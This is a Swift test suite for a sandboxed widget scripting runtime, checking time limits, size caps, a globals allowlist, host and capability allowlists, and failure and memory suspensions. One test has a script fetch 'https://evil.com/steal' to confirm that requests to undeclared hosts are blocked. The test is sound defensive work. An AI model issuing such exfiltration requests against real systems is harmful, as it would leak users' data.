import Foundation
import MacMaxxingCore
@testable import MacMaxxingWidgetRuntime
import XCTest

final class WidgetScriptRuntimeTests: XCTestCase {
    func testSetStateIsPublished() async {
        let harness = makeHarness(script: "widget.setState({a:1})")
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.status == .running && $0.state == ["a": 1] }
        XCTAssertNotNil(update)
    }

    func testActionReachesScript() async {
        let harness = makeHarness(script: """
        widget.onAction(function(name, payload) { widget.setState({last: name, payload: payload}) })
        """)
        await harness.runtime.start()
        await harness.runtime.send(action: "refresh", payload: ["force": true])

        let update = await harness.recorder.waitFor { $0.state["last"] == "refresh" }
        XCTAssertEqual(update?.state["payload"], ["force": true])
        XCTAssertEqual(update?.status, .running)
    }

    func testInfiniteLoopIsTerminatedWithinLimit() async {
        let harness = makeHarness(script: "while(true){}")
        let began = Date()
        // Start without awaiting it: the test keeps polling, so its thread is never blocked by the loop.
        let runtime = harness.runtime
        let start = Task { await runtime.start() }

        let update = await harness.recorder.waitFor(timeout: 1.5) {
            if case .failed = $0.status { return true }
            return false
        }
        XCTAssertEqual(update?.status, .failed("time limit exceeded"))
        XCTAssertLessThan(Date().timeIntervalSince(began), 1.5)
        await start.value
    }

    func testCallTimeLimitAppliesToActions() async {
        let harness = makeHarness(script: "widget.onAction(function() { while(true){} })")
        await harness.runtime.start()
        let began = Date()
        await harness.runtime.send(action: "spin", payload: .null)

        XCTAssertLessThan(Date().timeIntervalSince(began), 1.0)
        let update = await harness.recorder.waitFor { $0.status == .failed("time limit exceeded") }
        XCTAssertNotNil(update)
    }

    func testRepeatedFailuresSuspendWidget() async {
        let clock = FakeClock(Date(timeIntervalSince1970: 1_000_000))
        let harness = makeHarness(
            script: "widget.onAction(function() { throw new Error('boom') })",
            clock: { clock.now }
        )
        await harness.runtime.start()

        await harness.runtime.send(action: "a", payload: .null)
        let first = await harness.recorder.waitFor { $0.status == .failed("boom") }
        XCTAssertNotNil(first)

        clock.advance(120)
        await harness.runtime.send(action: "b", payload: .null)
        clock.advance(120)
        let third = clock.now
        await harness.runtime.send(action: "c", payload: .null)

        let suspended = await harness.recorder.waitFor {
            $0.status == .suspended(until: third.addingTimeInterval(600))
        }
        XCTAssertNotNil(suspended)
    }

    func testFailuresOutsideWindowDoNotSuspend() async {
        let clock = FakeClock(Date(timeIntervalSince1970: 1_000_000))
        let harness = makeHarness(
            script: "widget.onAction(function() { throw new Error('boom') })",
            clock: { clock.now }
        )
        await harness.runtime.start()
        for _ in 0..<3 {
            await harness.runtime.send(action: "a", payload: .null)
            clock.advance(601)
        }

        await harness.recorder.settle()
        XCTAssertFalse(harness.recorder.updates.contains {
            if case .suspended = $0.status { return true }
            return false
        })
    }

    func testOversizedStateIsRejected() async {
        let harness = makeHarness(script: """
        widget.setState({a: 1});
        widget.onAction(function() { widget.setState({big: "x".repeat(300 * 1024)}) });
        """)
        await harness.runtime.start()
        _ = await harness.recorder.waitFor { $0.state == ["a": 1] }
        await harness.runtime.send(action: "grow", payload: .null)

        let update = await harness.recorder.waitFor { $0.status == .failed("state too large") }
        XCTAssertEqual(update?.state, ["a": 1])
    }

    func testScriptCanCatchOrdinaryHostErrors() async {
        let harness = makeHarness(script: """
        try { widget.setState(5) } catch (error) { widget.setState({caught: error.message}) }
        """)
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["caught"] != nil }
        XCTAssertEqual(update?.state["caught"], "state must be an object")
        XCTAssertEqual(update?.status, .running)
    }

    func testFetchToUndeclaredHostIsRejected() async {
        let harness = makeHarness(script: """
        host.fetch("https://evil.com/steal").then(
            function() { widget.setState({result: "resolved"}) },
            function(error) { widget.setState({result: "rejected"}) }
        );
        """, hosts: ["api.github.com"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["result"] != nil }
        XCTAssertEqual(update?.state["result"], "rejected")
        XCTAssertEqual(harness.bridge.fetchRequests.count, 0)
    }

    func testFetchRejectsPlainHTTPEvenForDeclaredHost() async {
        let harness = makeHarness(script: """
        host.fetch("http://api.github.com/user").then(
            function() { widget.setState({result: "resolved"}) },
            function(error) { widget.setState({result: "rejected"}) }
        );
        """, hosts: ["api.github.com"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["result"] != nil }
        XCTAssertEqual(update?.state["result"], "rejected")
        XCTAssertEqual(harness.bridge.fetchRequests.count, 0)
    }

    func testFetchToDeclaredHostReachesBridge() async {
        let harness = makeHarness(script: """
        host.fetch("https://API.github.com/user", {method: "POST", headers: {"X-A": "1"}, body: "hi", account: "github"})
            .then(function(response) { widget.setState({status: response.status, body: response.body}) });
        """, hosts: ["api.github.com"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["status"] != nil }
        XCTAssertEqual(update?.state, ["status": 200, "body": "ok"])
        let request = harness.bridge.fetchRequests.first
        XCTAssertEqual(request?.url.absoluteString, "https://API.github.com/user")
        XCTAssertEqual(request?.method, "POST")
        XCTAssertEqual(request?.headers, ["X-A": "1"])
        XCTAssertEqual(request?.body, "hi")
        XCTAssertEqual(request?.account, "github")
    }

    func testHostCallResolvesWithBridgeResult() async {
        let harness = makeHarness(script: """
        host.call("system.health", "snapshot", {detail: true})
            .then(function(value) { widget.setState({cpu: value.cpu}) });
        """, capabilities: ["system.health"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["cpu"] != nil }
        XCTAssertEqual(update?.state["cpu"], 42)
        XCTAssertEqual(harness.bridge.capabilityCalls.first?.name, "system.health")
        XCTAssertEqual(harness.bridge.capabilityCalls.first?.method, "snapshot")
        XCTAssertEqual(harness.bridge.capabilityCalls.first?.arguments, ["detail": true])
    }

    func testUndeclaredCapabilityIsRejected() async {
        let harness = makeHarness(script: """
        host.call("files.read", "all", {}).then(
            function() { widget.setState({result: "resolved"}) },
            function(error) { widget.setState({result: error.message}) }
        );
        """, capabilities: ["system.health"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["result"] != nil }
        XCTAssertEqual(update?.state["result"], "capability not declared: files.read")
        XCTAssertTrue(harness.bridge.capabilityCalls.isEmpty)
    }

    func testOversizedCallArgumentsAreRejected() async {
        let harness = makeHarness(script: """
        host.call("system.health", "snapshot", {big: "x".repeat(1100 * 1024)}).then(
            function() { widget.setState({result: "resolved"}) },
            function(error) { widget.setState({result: error.message}) }
        );
        """, capabilities: ["system.health"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["result"] != nil }
        XCTAssertEqual(update?.state["result"], "arguments too large")
        XCTAssertTrue(harness.bridge.capabilityCalls.isEmpty)
    }

    func testOversizedFetchIsRejected() async {
        let harness = makeHarness(script: """
        host.fetch("https://api.github.com/x", {method: "POST", body: "x".repeat(1100 * 1024)}).then(
            function() { widget.setState({result: "resolved"}) },
            function(error) { widget.setState({result: error.message}) }
        );
        """, hosts: ["api.github.com"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["result"] != nil }
        XCTAssertEqual(update?.state["result"], "request too large")
        XCTAssertTrue(harness.bridge.fetchRequests.isEmpty)
    }

    func testFetchRejectsNonDefaultPort() async {
        let harness = makeHarness(script: """
        host.fetch("https://api.github.com:8443/x").then(
            function() { widget.setState({result: "resolved"}) },
            function(error) { widget.setState({result: "rejected"}) }
        );
        """, hosts: ["api.github.com"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["result"] != nil }
        XCTAssertEqual(update?.state["result"], "rejected")
        XCTAssertTrue(harness.bridge.fetchRequests.isEmpty)
    }

    func testPendingRequestsAreCapped() async {
        let harness = makeHarness(script: """
        var ok = 0, rejected = 0;
        for (var i = 0; i < 10; i++) {
            host.fetch("https://api.github.com/" + i).then(
                function() { ok += 1; widget.setState({ok: ok, rejected: rejected}) },
                function() { rejected += 1; widget.setState({ok: ok, rejected: rejected}) }
            );
        }
        """, hosts: ["api.github.com"])
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state == ["ok": 8, "rejected": 2] }
        XCTAssertNotNil(update)
        XCTAssertEqual(harness.bridge.fetchRequests.count, 8)
    }

    func testNoFileOrNetworkGlobalsExist() async {
        let harness = makeHarness(script: """
        widget.setState({types: [typeof require, typeof fetch, typeof XMLHttpRequest, typeof WebAssembly].join(",")})
        """)
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["types"] != nil }
        XCTAssertEqual(update?.state["types"], "undefined,undefined,undefined,undefined")
    }

    func testGlobalsAreLimitedToAllowlist() async {
        let harness = makeHarness(script: "widget.setState({names: Object.getOwnPropertyNames(globalThis)})")
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["names"] != nil }
        guard case .array(let values)? = update?.state["names"] else {
            return XCTFail("expected a list of global names")
        }
        let names = Set(values.compactMap(\.stringValue))
        let allowed: Set<String> = [
            "undefined", "NaN", "Infinity", "globalThis", "eval", "isNaN", "isFinite", "parseInt", "parseFloat",
            "escape", "unescape", "decodeURI", "decodeURIComponent", "encodeURI", "encodeURIComponent",
            "Object", "Function", "Array", "String", "Number", "Boolean", "Symbol", "BigInt", "Date", "RegExp",
            "Math", "JSON", "Reflect", "Proxy", "Promise", "Map", "Set", "WeakMap", "WeakSet", "WeakRef",
            "FinalizationRegistry", "Iterator", "Intl",
            "Error", "AggregateError", "EvalError", "RangeError", "ReferenceError", "SyntaxError", "TypeError",
            "URIError", "ArrayBuffer", "DataView", "Int8Array", "Uint8Array", "Uint8ClampedArray", "Int16Array",
            "Uint16Array", "Int32Array", "Uint32Array", "Float16Array", "Float32Array", "Float64Array",
            "BigInt64Array", "BigUint64Array",
            "widget", "host", "console"
        ]
        XCTAssertEqual(names.subtracting(allowed), [], "unexpected globals reach the script")
        XCTAssertTrue(names.isSuperset(of: ["widget", "host", "console", "JSON", "Promise"]))
    }

    func testLongLogLinesAreTruncated() async {
        let lines = LockedBox<[String]>([])
        let harness = makeHarness(script: "console.log('x'.repeat(10000))", log: { line in
            lines.mutate { $0.append(line) }
        })
        await harness.runtime.start()

        XCTAssertEqual(lines.value.count, 1)
        XCTAssertLessThanOrEqual(lines.value.first?.utf8.count ?? .max, 4_096)
        XCTAssertTrue(lines.value.first?.hasPrefix("xxxx") == true)
    }

    func testLogLinesPerEntryAreCapped() async {
        let lines = LockedBox<[String]>([])
        let harness = makeHarness(script: "for (var i = 0; i < 50; i++) { console.log('line ' + i) }", log: { line in
            lines.mutate { $0.append(line) }
        })
        await harness.runtime.start()

        XCTAssertEqual(lines.value.count, 20)
        XCTAssertEqual(lines.value.last, "line 19")
    }

    func testLongErrorMessagesAreTruncated() async {
        let lines = LockedBox<[String]>([])
        let harness = makeHarness(script: "throw new Error('y'.repeat(10000))", log: { line in
            lines.mutate { $0.append(line) }
        })
        await harness.runtime.start()

        let update = await harness.recorder.waitFor {
            if case .failed = $0.status { return true }
            return false
        }
        guard case .failed(let message)? = update?.status else { return XCTFail("expected a failure") }
        XCTAssertLessThanOrEqual(message.utf8.count, 4_096)
        XCTAssertTrue(message.hasPrefix("yyyy"))
        XCTAssertLessThan(lines.value.first?.utf8.count ?? .max, 4_096 + 200)
    }

    func testSettingsAreExposedAndUpdated() async {
        let harness = makeHarness(script: """
        widget.setState({theme: widget.settings.theme, showTemp: widget.settings.showTemp});
        widget.onSettings(function(settings) { widget.setState({theme: settings.theme, live: widget.settings.theme}) });
        """, settings: ["theme": "dark"])
        await harness.runtime.start()
        let initial = await harness.recorder.waitFor { $0.state["theme"] == "dark" }
        XCTAssertEqual(initial?.state["showTemp"], true, "manifest defaults fill missing settings")

        await harness.runtime.updateSettings(["theme": "light"])
        let updated = await harness.recorder.waitFor { $0.state["theme"] == "light" }
        XCTAssertEqual(updated?.state["live"], "light")
    }

    func testOnVisibleRunsWhenTheHostReportsTheDashboardShown() async {
        let harness = makeHarness(script: """
        var shown = 0;
        widget.onVisible(function() { shown += 1; widget.setState({shown: shown}) });
        widget.setState({shown: shown});
        """)
        await harness.runtime.start()
        _ = await harness.recorder.waitFor { $0.state["shown"] == 0 }
        await harness.runtime.notifyVisible()
        let update = await harness.recorder.waitFor { $0.state["shown"] == 1 }
        XCTAssertNotNil(update, "widget.onVisible handler ran")
    }

    func testStorageRoundTripsThroughBridge() async {
        let harness = makeHarness(script: """
        var stored = widget.storage.get();
        widget.storage.set({count: (stored.count || 0) + 1});
        widget.setState(widget.storage.get());
        """)
        harness.bridge.storage = ["count": 4]
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.state["count"] != nil }
        XCTAssertEqual(update?.state, ["count": 5])
        XCTAssertEqual(harness.bridge.storage, ["count": 5])
    }

    func testOversizedStorageIsRejected() async {
        let harness = makeHarness(script: """
        widget.storage.set({big: "x".repeat(1100 * 1024)});
        """)
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.status == .failed("storage too large") }
        XCTAssertNotNil(update)
        XCTAssertEqual(harness.bridge.storage, .object([:]))
    }

    func testConsoleLogReachesLogSink() async {
        let lines = LockedBox<[String]>([])
        let harness = makeHarness(script: "console.log('hello', 3, {a: 1})", log: { line in
            lines.mutate { $0.append(line) }
        })
        await harness.runtime.start()

        XCTAssertEqual(lines.value, ["hello 3 {\"a\":1}"])
    }

    func testStopCancelsTimers() async throws {
        // Ticks are observed through the log sink, which (unlike `updates`) stays open after stop().
        let ticks = LockedBox<Int>(0)
        let harness = makeHarness(script: "widget.every(2, function() { console.log('tick') });", log: { line in
            if line == "tick" { ticks.mutate { $0 += 1 } }
        })
        await harness.runtime.start()
        // A 2 s timer may fire up to its 0.2 s leeway late, and later still on a loaded machine.
        let deadline = Date().addingTimeInterval(6)
        while ticks.value == 0, Date() < deadline {
            try await Task.sleep(nanoseconds: 20_000_000)
        }
        XCTAssertEqual(ticks.value, 1, "the timer fires before stop")

        await harness.runtime.stop()
        try await Task.sleep(nanoseconds: 2_600_000_000)
        XCTAssertEqual(ticks.value, 1, "no tick after stop")
    }

    func testPausedTimersDoNotRunAndResumeRefreshesAScriptWithoutOnVisible() async throws {
        let ticks = LockedBox<Int>(0)
        let harness = makeHarness(script: "widget.every(2, function() { console.log('tick') });", log: { line in
            if line == "tick" { ticks.mutate { $0 += 1 } }
        })
        await harness.runtime.setHidden(true)
        await harness.runtime.start()
        try await Task.sleep(nanoseconds: 2_600_000_000)
        XCTAssertEqual(ticks.value, 0, "a timer created while hidden stays inactive")

        await harness.runtime.setHidden(false)
        XCTAssertEqual(ticks.value, 1, "resuming runs the callbacks once so the state is fresh")
        await harness.runtime.stop()
    }

    func testResumeLeavesRefreshToOnVisibleWhenTheScriptHasOne() async throws {
        let ticks = LockedBox<Int>(0)
        let harness = makeHarness(script: """
        widget.onVisible(function() {});
        widget.every(2, function() { console.log('tick') });
        """, log: { line in
            if line == "tick" { ticks.mutate { $0 += 1 } }
        })
        await harness.runtime.start()
        await harness.runtime.setHidden(true)
        await harness.runtime.setHidden(false)
        XCTAssertEqual(ticks.value, 0)
        await harness.runtime.stop()
    }

    func testStopWhilePausedReleasesTheTimersWithoutTicking() async throws {
        let ticks = LockedBox<Int>(0)
        let harness = makeHarness(script: "widget.every(2, function() { console.log('tick') });", log: { line in
            if line == "tick" { ticks.mutate { $0 += 1 } }
        })
        await harness.runtime.start()
        await harness.runtime.setHidden(true)
        await harness.runtime.stop()
        try await Task.sleep(nanoseconds: 2_600_000_000)
        XCTAssertEqual(ticks.value, 0)
    }

    func testStopCancelsPendingBridgeCalls() async throws {
        let harness = makeHarness(script: """
        host.call("system.health", "read").then(function () { widget.setState({ done: true }) });
        host.fetch("https://api.github.com/x");
        """, hosts: ["api.github.com"], capabilities: ["system.health"])
        harness.bridge.hangs = true
        await harness.runtime.start()
        let deadline = Date().addingTimeInterval(2)
        while harness.bridge.inFlight < 2, Date() < deadline {
            try await Task.sleep(nanoseconds: 10_000_000)
        }
        XCTAssertEqual(harness.bridge.inFlight, 2, "both bridge calls are waiting")

        await harness.runtime.stop()
        while harness.bridge.cancelled < 2, Date() < deadline.addingTimeInterval(1) {
            try await Task.sleep(nanoseconds: 10_000_000)
        }
        XCTAssertEqual(harness.bridge.cancelled, 2, "stop() cancels in-flight host.call and host.fetch work")
    }

    func testScriptlessEnvelopeRunsWithEmptyState() async {
        let harness = makeHarness(script: nil)
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.status == .running }
        XCTAssertEqual(update?.state, .object([:]))
    }

    func testUnavailableLimiterFailsCommunityPackages() async {
        let harness = makeHarness(script: "widget.setState({a: 1})", limiter: .unavailable)
        await harness.runtime.start()

        let update = await harness.recorder.waitFor {
            if case .failed = $0.status { return true }
            return false
        }
        XCTAssertEqual(update?.status, .failed("runtime unavailable"))
    }

    func testUnavailableLimiterStillRunsOfficialPackages() async {
        let harness = makeHarness(
            script: "widget.setState({a: 1})",
            packageID: "app.macmaxxing.system-health",
            limiter: .unavailable,
            trust: .official
        )
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.status == .running && $0.state == ["a": 1] }
        XCTAssertNotNil(update)
    }

    func testSystemLimiterResolvesOnThisMachine() {
        XCTAssertTrue(WidgetExecutionLimiter.system.isAvailable)
    }

    func testInstanceStorageKeyCombinesPageAndWidget() {
        let page = UUID(uuidString: "00000000-0000-0000-0000-000000000001")!
        let instance = WidgetInstanceID(pageID: page, widget: .package(WidgetPackageID(rawValue: "a.b.c")))
        XCTAssertEqual(instance.storageKey, "00000000-0000-0000-0000-000000000001|package:a.b.c")
    }

    // MARK: - Helpers

    // MARK: - Trust, promise failures, memory watchdog

    func testCommunityTrustAppliesLimiterEvenForOfficialPrefixID() async {
        let harness = makeHarness(
            script: "widget.setState({a:1})",
            packageID: "app.macmaxxing.looks-official",
            limiter: .unavailable,
            trust: .community
        )
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.status == .failed("runtime unavailable") }
        XCTAssertNotNil(update)
    }

    func testOfficialTrustSkipsLimiter() async {
        let harness = makeHarness(
            script: "widget.setState({a:1})",
            packageID: "community.example.trusted-by-host",
            limiter: .unavailable,
            trust: .official
        )
        await harness.runtime.start()

        let update = await harness.recorder.waitFor { $0.status == .running && $0.state == ["a": 1] }
        XCTAssertNotNil(update)
    }

    func testThrowInPromiseCallbackCountsTowardSuspension() async {
        let clock = FakeClock(Date(timeIntervalSince1970: 1_000_000))
        let harness = makeHarness(
            script: """
            widget.onAction(function() { Promise.resolve().then(function() { throw new Error('late boom') }) })
            """,
            clock: { clock.now }
        )
        await harness.runtime.start()
        for _ in 0..<3 {
            await harness.runtime.send(action: "go", payload: .null)
            clock.advance(60)
        }

        let suspended = await harness.recorder.waitFor {
            if case .suspended(_, .failures) = $0.status { return true }
            return false
        }
        XCTAssertNotNil(suspended)
    }

    func testUnhandledPromiseRejectionCounted() async throws {
        // The runtime counts these through a private JavaScriptCore hook looked up with dlsym; where a
        // future system no longer exports it, unhandled rejections are documented as uncounted.
        let image = dlopen("/System/Library/Frameworks/JavaScriptCore.framework/JavaScriptCore", RTLD_NOW)
        try XCTSkipIf(
            image.flatMap { dlsym($0, "JSGlobalContextSetUnhandledRejectionCallback") } == nil,
            "JavaScriptCore does not export JSGlobalContextSetUnhandledRejectionCallback on this system"
        )
        let harness = makeHarness(script: "widget.onAction(function() { Promise.reject(new Error('nobody listens')) })")
        await harness.runtime.start()
        await harness.runtime.send(action: "go", payload: .null)

        let failed = await harness.recorder.waitFor {
            if case .failed(let message) = $0.status { return message.contains("nobody listens") }
            return false
        }
        XCTAssertNotNil(failed)
    }

    func testHandledRejectionNotCounted() async {
        let harness = makeHarness(script: """
        widget.onAction(function() {
            Promise.reject(new Error('handled')).catch(function() { widget.setState({caught: true}) })
        })
        """)
        await harness.runtime.start()
        await harness.runtime.send(action: "go", payload: .null)

        let update = await harness.recorder.waitFor { $0.state["caught"] == true }
        XCTAssertNotNil(update)
        XCTAssertFalse(harness.recorder.updates.contains {
            if case .failed = $0.status { return true }
            return false
        })
    }

    func testWatchdogSuspendsRuntimeForMemoryAndResumesAfterWindow() async {
        let clock = FakeClock(Date(timeIntervalSince1970: 1_000_000))
        let sampler = ScriptedSampler()
        let watchdog = WidgetMemoryWatchdog(sampler: sampler, interval: .seconds(3600))
        let harness = makeHarness(
            script: """
            widget.setState({ready: true});
            widget.onAction(function() {});
            """,
            clock: { clock.now },
            watchdog: watchdog
        )
        await harness.runtime.start()
        // The sampler jumps 600 MiB (past the hard limit) between the beginning and the end of the call.
        sampler.advanceOnEachRead(by: 600 * 1_048_576)
        await harness.runtime.send(action: "grow", payload: .null)

        let suspended = await harness.recorder.waitFor {
            if case .suspended(_, .memory) = $0.status { return true }
            return false
        }
        XCTAssertNotNil(suspended)

        sampler.advanceOnEachRead(by: 0)
        await harness.runtime.send(action: "later", payload: .null)
        await harness.recorder.settle()
        XCTAssertFalse(harness.recorder.updates.last.map { $0.status == .running } ?? false, "still inside the suspension window")

        clock.advance(601)
        await harness.runtime.send(action: "later", payload: .null)
        let resumed = await harness.recorder.waitFor { $0.status == .running && $0.state == ["ready": true] }
        XCTAssertNotNil(resumed)
    }

    private struct Harness {
        let runtime: WidgetScriptRuntime
        let bridge: FakeBridge
        let recorder: UpdateRecorder
    }

    private func makeHarness(
        script: String?,
        hosts: [String] = [],
        capabilities: [String] = [],
        settings: [String: JSONValue] = [:],
        packageID: String = "community.example.runtime-test",
        clock: @escaping @Sendable () -> Date = Date.init,
        limiter: WidgetExecutionLimiter = .system,
        trust: WidgetScriptTrust = .community,
        watchdog: WidgetMemoryWatchdog? = nil,
        log: @escaping @Sendable (String) -> Void = { _ in }
    ) -> Harness {
        let id = WidgetPackageID(rawValue: packageID)
        let envelope = makeEnvelope(id: id, script: script, hosts: hosts, capabilities: capabilities)
        let bridge = FakeBridge()
        let runtime = WidgetScriptRuntime(
            envelope: envelope,
            instance: WidgetInstanceID(pageID: UUID(), widget: .package(id)),
            settings: settings,
            bridge: bridge,
            trust: trust,
            clock: clock,
            limiter: limiter,
            watchdog: watchdog,
            log: log
        )
        let recorder = UpdateRecorder(stream: runtime.updates)
        addTeardownBlock { await runtime.stop() }
        return Harness(runtime: runtime, bridge: bridge, recorder: recorder)
    }

    private func makeEnvelope(
        id: WidgetPackageID,
        script: String?,
        hosts: [String],
        capabilities: [String]
    ) -> WidgetPackageEnvelope {
        let sizes: [AppWidgetSize] = [.twoByThree, .twoByFour]
        let node = WidgetViewNode.vstack(spacing: nil, children: [.text("{{state.a}}", style: .value)])
        return WidgetPackageEnvelope(
            manifest: WidgetPackageV2Manifest(
                id: id,
                version: "1.0.0",
                author: WidgetPackageAuthor(name: "Example"),
                presentation: WidgetPackagePresentation(
                    title: "Deneme",
                    summary: "Betik ortamı denemesi.",
                    category: "Sistem",
                    systemImageName: "heart",
                    defaultSize: sizes[0],
                    allowedSizes: sizes
                ),
                capabilities: capabilities.map { WidgetCapabilityRequirement(name: $0, version: 1) },
                allowedNetworkHosts: hosts,
                refreshIntervalSeconds: 60,
                defaultSettings: ["showTemp": .bool(true), "theme": "system"]
            ),
            views: Dictionary(uniqueKeysWithValues: sizes.map { ($0.rawValue, node) }),
            script: script
        )
    }
}

// MARK: - Test doubles

final class LockedBox<Value: Sendable>: @unchecked Sendable {
    private let lock = NSLock()
    private var stored: Value

    init(_ value: Value) { stored = value }

    var value: Value {
        lock.lock()
        defer { lock.unlock() }
        return stored
    }

    func mutate(_ body: (inout Value) -> Void) {
        lock.lock()
        defer { lock.unlock() }
        body(&stored)
    }
}

final class FakeClock: @unchecked Sendable {
    private let box: LockedBox<Date>

    init(_ start: Date) { box = LockedBox(start) }

    var now: Date { box.value }

    func advance(_ seconds: TimeInterval) {
        box.mutate { $0 = $0.addingTimeInterval(seconds) }
    }
}

final class FakeBridge: WidgetHostBridge, @unchecked Sendable {
    struct CapabilityCall: Sendable {
        let name: String
        let method: String
        let arguments: JSONValue
        var userInitiated = false
    }

    private let calls = LockedBox<[CapabilityCall]>([])
    private let requests = LockedBox<[WidgetFetchRequest]>([])
    private let storageBox = LockedBox<JSONValue>(.object([:]))
    private let hangBox = LockedBox(false)
    private let inFlightBox = LockedBox(0)
    private let cancelledBox = LockedBox(0)
    private let failureBox = LockedBox<WidgetCapabilityError?>(nil)

    /// When set, capability calls fail with this error.
    var failure: WidgetCapabilityError? {
        get { failureBox.value }
        set { failureBox.mutate { $0 = newValue } }
    }

    /// When set, calls wait until their task is cancelled (and count it) instead of answering.
    var hangs: Bool {
        get { hangBox.value }
        set { hangBox.mutate { $0 = newValue } }
    }
    var inFlight: Int { inFlightBox.value }
    var cancelled: Int { cancelledBox.value }

    private func hangUntilCancelled() async throws {
        inFlightBox.mutate { $0 += 1 }
        do {
            while true { try await Task.sleep(nanoseconds: 10_000_000) }
        } catch {
            cancelledBox.mutate { $0 += 1 }
            throw error
        }
    }

    var capabilityCalls: [CapabilityCall] { calls.value }
    var fetchRequests: [WidgetFetchRequest] { requests.value }
    var storage: JSONValue {
        get { storageBox.value }
        set { storageBox.mutate { $0 = newValue } }
    }

    func callCapability(_ name: String, method: String, arguments: JSONValue, userInitiated: Bool) async throws -> JSONValue {
        calls.mutate { $0.append(CapabilityCall(name: name, method: method, arguments: arguments, userInitiated: userInitiated)) }
        if let failure = failureBox.value { throw failure }
        if hangs { try await hangUntilCancelled() }
        return ["cpu": 42]
    }

    func fetch(_ request: WidgetFetchRequest) async throws -> WidgetFetchResponse {
        requests.mutate { $0.append(request) }
        if hangs { try await hangUntilCancelled() }
        return WidgetFetchResponse(status: 200, body: "ok")
    }

    func loadStorage() -> JSONValue { storageBox.value }

    func saveStorage(_ value: JSONValue) throws {
        storageBox.mutate { $0 = value }
    }
}

/// Drains the runtime's update stream on its own task so tests can poll without consuming it.
final class UpdateRecorder: @unchecked Sendable {
    private let box = LockedBox<[WidgetRuntimeUpdate]>([])
    private var task: Task<Void, Never>?

    init(stream: AsyncStream<WidgetRuntimeUpdate>) {
        let box = box
        task = Task {
            for await update in stream {
                box.mutate { $0.append(update) }
            }
        }
    }

    deinit { task?.cancel() }

    var updates: [WidgetRuntimeUpdate] { box.value }

    func waitFor(
        timeout: TimeInterval = 2,
        _ predicate: (WidgetRuntimeUpdate) -> Bool
    ) async -> WidgetRuntimeUpdate? {
        let deadline = Date().addingTimeInterval(timeout)
        while Date() < deadline {
            if let match = updates.last(where: predicate) { return match }
            try? await Task.sleep(nanoseconds: 10_000_000)
        }
        return updates.last(where: predicate)
    }

    /// Gives already-yielded updates time to reach the recorder.
    func settle() async {
        try? await Task.sleep(nanoseconds: 100_000_000)
    }
}

extension JSONValue: ExpressibleByIntegerLiteral,
    ExpressibleByStringLiteral,
    ExpressibleByBooleanLiteral,
    ExpressibleByDictionaryLiteral {
    public init(integerLiteral value: Int) { self = .number(Double(value)) }
    public init(stringLiteral value: String) { self = .string(value) }
    public init(booleanLiteral value: Bool) { self = .bool(value) }
    public init(dictionaryLiteral elements: (String, JSONValue)...) {
        self = .object(Dictionary(uniqueKeysWithValues: elements))
    }
}

/// A footprint sampler whose readings the test controls.
final class ScriptedSampler: WidgetFootprintSampling, @unchecked Sendable {
    private let lock = NSLock()
    private var value: UInt64 = 0
    private var step: UInt64 = 0
    private var reads = 0

    func set(_ bytes: UInt64) { lock.withLock { value = bytes } }
    /// Every following read returns a footprint `bytes` higher than the previous one.
    func advanceOnEachRead(by bytes: UInt64) { lock.withLock { step = bytes } }
    var readCount: Int { lock.withLock { reads } }

    func footprintBytes() -> UInt64 {
        lock.withLock {
            reads += 1
            defer { value += step }
            return value
        }
    }
}
